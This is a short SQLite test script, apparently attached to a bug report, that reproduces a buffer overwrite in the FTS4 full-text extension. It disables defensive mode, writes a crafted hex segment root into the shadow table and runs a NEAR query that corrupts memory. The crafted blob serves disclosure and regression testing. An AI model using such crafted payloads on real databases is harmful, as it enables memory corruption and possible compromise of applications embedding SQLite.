-- Annex: check-in d829805113 (2026-12-18, "Fix a buffer overwrite in fts3 that could occur
-- within a NEAR query on a corrupt db", Bug 49 of Anthropic-20261216), upstream test
-- test/fts3corrupt5.test 2.1/2.2: crafted FTS4 segment root whose position list steps
-- backwards -> fts3PoslistMerge (via fts3PoslistNearMerge / fts3EvalNearTrim) writes past
-- the buffer it rewrites in place.  Read-only MATCH query, no SQL from schema needed.
-- Run: ASAN_OPTIONS=detect_leaks=0:abort_on_error=1 sqlite3_353_asan :memory: < this file
.dbconfig defensive off
CREATE VIRTUAL TABLE t2 USING fts4(a);
INSERT INTO t2(rowid, a) VALUES(1, 'aa bb');
UPDATE t2_segdir SET root = x'000261612b019401070707f8ffffffffffffffff01050607080808040807050703060505070307060807060508070300000262622e01550505080706070806050604070708060304080708070806040706080307050707080308080603030506060600';
SELECT rowid FROM t2 WHERE t2 MATCH 'aa* NEAR bb*';
